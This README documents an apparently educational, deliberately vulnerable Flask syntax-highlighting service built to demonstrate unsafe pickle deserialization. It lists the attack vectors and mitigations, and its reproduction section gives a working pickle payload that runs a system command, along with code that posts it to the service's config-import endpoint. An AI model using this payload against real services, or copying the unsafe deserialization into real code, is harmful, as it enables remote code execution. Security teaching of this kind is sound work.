# Code Highlighter Service - Vulnerability Demo

[![Python 3.8+](https://img.shields.io/badge/python-3.8+-blue.svg)](https://www.python.org/downloads/)
[![Security: Vulnerable](https://img.shields.io/badge/security-VULNERABLE-red.svg)](KNOWN_ISSUE.md)

## ⚠️ WARNING

**This project contains DELIBERATE security vulnerabilities for educational and testing purposes.**  
**DO NOT use this code in production environments.**

## Overview

This is a minimal code syntax highlighting service that demonstrates an **Unsafe Pickle Deserialization** vulnerability. The service allows users to:

- Upload code snippets for syntax highlighting
- Customize highlighting themes and settings
- Save/load user configurations

**The Problem**: User configurations are serialized using Python's `pickle` module, which allows arbitrary code execution when deserializing untrusted data.

## Project Structure

```
issue_project/
├── src/
│   ├── __init__.py
│   ├── app.py                 # Flask web service
│   ├── config_manager.py      # Config management (VULNERABLE)
│   └── highlighter.py         # Syntax highlighting logic
├── tests/
│   ├── __init__.py
│   ├── test_security.py       # Security tests (FAIL - expose vulnerability)
│   └── test_highlighter.py    # Functional tests (PASS)
├── data/
│   └── example_code.py        # Sample code for testing
├── requirements.txt           # Python dependencies
├── run_tests.bat             # Windows test runner script
├── README.md                 # This file
└── KNOWN_ISSUE.md            # Vulnerability details and mitigation
```

## Quick Start

### Prerequisites

- Python 3.8 or higher
- pip (Python package manager)
- Windows 11 (or any Windows with PowerShell)

### Installation & Running Tests

**One-Command Setup:**

```batch
run_tests.bat
```

This script will:
1. Install all dependencies from `requirements.txt`
2. Run functional tests (should pass)
3. Run security tests (should **fail**, proving the vulnerability)

### Manual Setup

If you prefer manual steps:

```batch
# Install dependencies
python -m pip install -r requirements.txt

# Run functional tests
python -m pytest tests/test_highlighter.py -v

# Run security tests (these will FAIL)
python -m pytest tests/test_security.py -v
```

## Vulnerability Description

### Type: Insecure Deserialization (CWE-502)

**Location**: `src/config_manager.py`

**Vulnerable Functions**:
- `load_config_from_data()` - Line 68
- `import_config_file()` - Line 81
- `load_config()` - Line 55

**Root Cause**: The application uses `pickle.load()` and `pickle.loads()` to deserialize user-provided configuration data without validation.

### Attack Vectors

1. **API Endpoint**: `POST /config/import` - Accepts base64-encoded pickle data
2. **File Upload**: Users can upload malicious `.config` files
3. **Stored Configs**: Previously saved configs can be replaced with malicious ones

### Impact

- **Remote Code Execution (RCE)**: Attacker can execute arbitrary system commands
- **Data Exfiltration**: Read sensitive files, environment variables, secrets
- **Privilege Escalation**: If service runs with elevated privileges
- **Lateral Movement**: Compromise other systems on the network

## Test Results

### Expected Behavior

**Functional Tests** (`test_highlighter.py`):
- ✅ All tests should **PASS** - core functionality works correctly

**Security Tests** (`test_security.py`):
- ❌ All tests should **FAIL** - this proves the vulnerability exists

### Test Details

The security tests demonstrate:

1. `test_pickle_deserialization_allows_code_execution` - Proves arbitrary code execution
2. `test_config_file_upload_enables_rce` - Shows file upload attack vector
3. `test_api_endpoint_vulnerable_to_payload_injection` - Demonstrates API exploitation
4. `test_legitimate_config_still_works` - Sanity check (should pass)
5. `test_attacker_can_read_environment_variables` - Shows data exfiltration
6. `test_no_input_validation_on_deserialization` - Proves lack of validation

### Proof of Exploit

When security tests run, they create a file called `pwned.txt` if code execution succeeds. This file is proof that the vulnerability is exploitable.

## Example Usage

### Running the Service

```batch
python src/app.py
```

The service will start on `http://localhost:5000`

### Testing with cURL (Windows)

**Highlight code:**
```powershell
curl -X POST http://localhost:5000/highlight ^
  -H "Content-Type: application/json" ^
  -d "{\"code\": \"print('hello')\", \"language\": \"python\"}"
```

**Save configuration:**
```powershell
curl -X POST http://localhost:5000/config/save ^
  -H "Content-Type: application/json" ^
  -d "{\"user_id\": \"test\", \"config\": {\"theme\": \"monokai\"}}"
```

## Reproducing the Vulnerability

### Step 1: Create Malicious Payload

```python
import pickle
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ('calc.exe',))  # Opens calculator on Windows

malicious_data = pickle.dumps(Exploit())
```

### Step 2: Send to Vulnerable Endpoint

```python
import base64
import requests

payload_b64 = base64.b64encode(malicious_data).decode()
response = requests.post(
    'http://localhost:5000/config/import',
    json={'config_data': payload_b64}
)
```

### Step 3: Observe Code Execution

Calculator application will launch, proving remote code execution.

## Mitigation Strategies

See [KNOWN_ISSUE.md](KNOWN_ISSUE.md) for detailed mitigation strategies.

**Quick fixes**:
1. Replace `pickle` with `json` for serialization
2. Implement input validation and sanitization
3. Use digital signatures to verify config authenticity
4. Run service with minimal privileges
5. Implement sandboxing for deserialization

## Development

### Running Individual Tests

```batch
# Run specific test file
python -m pytest tests/test_security.py -v

# Run specific test
python -m pytest tests/test_security.py::TestPickleDeserializationVulnerability::test_pickle_deserialization_allows_code_execution -v

# Run with coverage
python -m pytest --cov=src tests/ -v
```

### Project Dependencies

- **Flask** (3.0.0): Web framework
- **Pygments** (2.17.2): Syntax highlighting engine
- **pytest** (7.4.3): Testing framework
- **pytest-cov** (4.1.0): Coverage reporting

## References

- [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html)
- [OWASP: Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
- [Python pickle module documentation](https://docs.python.org/3/library/pickle.html)

## License

This project is for educational purposes only. No license granted for production use.

## Authors

Created for security vulnerability demonstration and testing purposes.
